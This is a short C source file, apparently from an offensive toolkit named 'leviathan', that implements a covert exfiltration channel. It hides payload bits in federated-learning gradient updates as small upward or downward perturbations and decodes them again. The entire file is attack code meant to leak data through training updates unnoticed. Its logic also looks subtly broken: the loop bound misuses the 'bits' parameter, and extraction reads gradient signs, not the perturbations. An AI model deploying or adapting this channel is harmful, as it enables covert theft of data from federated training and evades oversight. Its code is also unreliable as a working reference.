#include "../include/leviathan.h"
/* exfil_via_grad.c — gradient-noise exfiltration channel.
 * Modulates gradient updates during FL with a covert data channel:
 * bit 1 = upward perturbation, bit 0 = downward perturbation. */
void lv_grad_exfil_embed(float*grad,int n,const u8*payload,int bits){
 for(int i=0;i<n&&i<bits*8;i++){float dir=(payload[i/8]>>(i%8))&1?0.001f:-0.001f;grad[i]+=dir;}
}
void lv_grad_exfil_extract(const float*grad,int n,u8*payload,int bytes){
 for(int b=0;b<bytes;b++){payload[b]=0;for(int i=0;i<8;i++){if(b*8+i<n){payload[b]|=(grad[b*8+i]>0?1:0)<<i;}}}
}
